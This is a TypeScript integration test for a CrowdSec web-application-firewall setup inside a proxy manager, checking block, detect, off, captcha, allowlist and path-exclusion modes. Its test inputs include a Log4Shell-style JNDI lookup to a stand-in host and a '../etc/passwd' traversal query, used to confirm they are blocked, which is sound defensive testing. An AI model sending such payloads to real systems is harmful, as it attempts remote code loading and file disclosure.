import { join } from "node:path";
import { managedRoots, readConfig } from "../paths";
import { createFileSystem } from "../adapters/fs";
import * as spawn from "../adapters/spawn";
import { createLogger } from "../adapters/logger";
import { openDatabase } from "../adapters/sqlite";
import { createSecretBox, loadOrCreateMasterKey } from "../adapters/secrets";
import { migrateCore, prepareLayout } from "../main";
import { migrateNginx } from "../nginx/migration";
import { createCrowdsecArea } from "./area";

const paths = readConfig({});
const files = createFileSystem(managedRoots(paths));
prepareLayout(paths.dataDir, paths.runDir, files); process.umask(0o077);
const db = openDatabase(join(paths.dataDir, "npc.sqlite"), files);
migrateCore(db); migrateNginx(db);
const secrets = createSecretBox(loadOrCreateMasterKey(paths.dataDir, files));
files.mkdir("/data/fixtures");
const area = createCrowdsecArea({ db, files, paths, secrets, logger: createLogger("crowdsec-probe"), nginx: { reopen: () => true },
  processes: { run: spawn.run, start(argv, options) {
    const child = spawn.start(argv, options);
    return { ...child, exited: child.exited.then((result) => {
      if (argv[0] === paths.cscliBinary && argv[6] === "list" && !result.exitCode) {
        const name = argv[5];
        if (name && /^[a-z-]+$/.test(name)) files.writeText(`/data/fixtures/${name}.${argv[4] === "raw" ? "raw.csv" : "json"}`, result.stdout);
      }
      if (result.exitCode) console.error("PROBE command failed:", argv[0], argv[5], argv[6], result.stderr.slice(0, 8000));
      return result;
    }) };
  } } });
const assert = (value: boolean, message: string) => { if (!value) throw new Error(message); };
let lastResponse = "";
async function request(host: string, payload: boolean, ip = "198.51.100.7", uri = "/") {
  const key = area.renderContext().apiKey;
  if (!key) throw new Error("Missing key");
  const response = await fetch("http://127.0.0.1:7422/", { signal: AbortSignal.timeout(2000), headers: {
    "X-Crowdsec-Appsec-Api-Key": key, "X-Crowdsec-Appsec-Ip": ip,
    "X-Crowdsec-Appsec-Host": host, "X-Crowdsec-Appsec-Uri": uri, "X-Crowdsec-Appsec-Verb": "GET",
    "User-Agent": payload ? "${jndi:ldap://evil/x}" : "npc-integration", "X-Crowdsec-Appsec-User-Agent": payload ? "${jndi:ldap://evil/x}" : "npc-integration",
  } });
  const body = await response.text(); lastResponse = body; console.log("APPSEC", host, payload ? "JNDI" : uri, ip, response.status, body.slice(0, 200));
  return response.status;
}
try {
  db.execute(`INSERT INTO proxy_hosts(domain_names, forward_scheme, forward_host, forward_port, waf_mode, owner_user_id, created_at, updated_at)
    VALUES ('["exact.acceptance.test"]', 'http', '127.0.0.1', 81, 'block', 1, ?, ?)`, [new Date().toISOString(), new Date().toISOString()]);
  db.execute(`INSERT INTO proxy_hosts(domain_names, forward_scheme, forward_host, forward_port, waf_mode, owner_user_id, created_at, updated_at)
    VALUES ('["*.acceptance.test"]', 'http', '127.0.0.1', 81, 'detect', 1, ?, ?)`, [new Date().toISOString(), new Date().toISOString()]);
  await area.bootstrap();
  const parser = join(paths.crowdsecDir, "parsers/s00-raw/syslog-logs.yaml");
  const parserTarget = files.readlink(parser);
  const marker = join(paths.crowdsecDir, ".seed-version");
  const version = files.readText(marker);
  files.removeSymlink(parser); files.remove(parserTarget); files.remove(marker);
  await area.bootstrap();
  assert(files.readlink(parser) === parserTarget && files.exists(parserTarget), "Seed parser file/link not restored");
  assert(files.readText(marker) === version, "Seed fingerprint not restored");
  const parsers = (await area.cscli.hubList()).parsers ?? [];
  assert(parsers.some((item) => item.name === "crowdsecurity/syslog-logs" && (item.status ?? "").toLowerCase().includes("enabled")), "Restored parser not enabled");
  console.log("SEED SYNC INTEGRATION PASS: existing .seed-ready; missing parser file/link restored; marker rewritten; syslog-logs enabled");
  await area.bootstrap(); await area.start();
  assert(area.status().lapi, "LAPI unavailable");
  assert(await request("exact.acceptance.test", false) === 200, "Benign request rejected");
  assert(await request("exact.acceptance.test", true) === 403, "JNDI not blocked");
  assert(await request("wildcard.acceptance.test", true) === 200, "Wildcard detect host blocked");
  assert(await request("exact.acceptance.test", false, "198.51.100.7", "/?file=../../../../etc/passwd") === 403, "Traversal not blocked");
  assert(await request("exact.acceptance.test", true, "192.168.1.2") === 200, "Private allowlist not honored");
  db.execute("UPDATE proxy_hosts SET waf_mode = 'detect'"); await area.applyAppsec();
  assert(await request("EXACT.ACCEPTANCE.TEST:18443", true) === 200, "Detect mode blocked a host with port/case");
  await new Promise((resolve) => setTimeout(resolve, 1500));
  const alerts = await area.cscli.alertsQuery({ limit: 100 }); assert(alerts.length > 0, "No AppSec alerts");
  db.execute("UPDATE proxy_hosts SET waf_mode = 'off'"); await area.applyAppsec();
  const before = (await area.cscli.alertsQuery({ limit: 100 })).length;
  assert(await request("exact.acceptance.test", true) === 200, "Off mode blocked");
  await new Promise((resolve) => setTimeout(resolve, 1500));
  assert((await area.cscli.alertsQuery({ limit: 100 })).length === before, "Off mode generated an alert");
  db.execute("UPDATE proxy_hosts SET waf_mode = 'block', waf_remediation = 'captcha'"); await area.applyAppsec();
  assert(await request("exact.acceptance.test", true) === 403 && lastResponse.includes('"action":"captcha"'), "Captcha remediation missing");
  db.execute("UPDATE proxy_hosts SET waf_remediation = 'ban'");
  db.execute("INSERT INTO waf_exclusions(proxy_host_id, kind, value, note, created_at) VALUES (1, 'path', '/safe/', '', ?)", [new Date().toISOString()]);
  await area.applyAppsec();
  assert(await request("exact.acceptance.test", true, "198.51.100.7", "/safe/test") === 200, "Path exclusion did not take effect");
  assert(await request("exact.acceptance.test", true) === 403, "Path exclusion leaked to another path");
  await area.cscli.decisionsAdd({ value: "198.51.100.9", type: "ban", duration: "2m", reason: "integration" });
  const decisions = await area.cscli.decisionsRaw(); assert(decisions.length > 0, "No decisions");
  for (const decision of decisions) if (decision.value === "198.51.100.9") await area.cscli.decisionsDelete(decision.id);
  await area.cscli.hubList(); await area.cscli.appsecRulesList(); await area.cscli.collectionsList();
  await area.cscli.bouncersList(); await area.cscli.machinesList(); await area.cscli.allowlistsList();
  console.log("CROWDSEC INTEGRATION PASS: offline bootstrap twice; LAPI; benign 200; JNDI/traversal 403; private allowlist; detect 200; off no alert; captcha; path exclusion; real JSON fixtures");
} finally { await area.stop(); db.close(); }
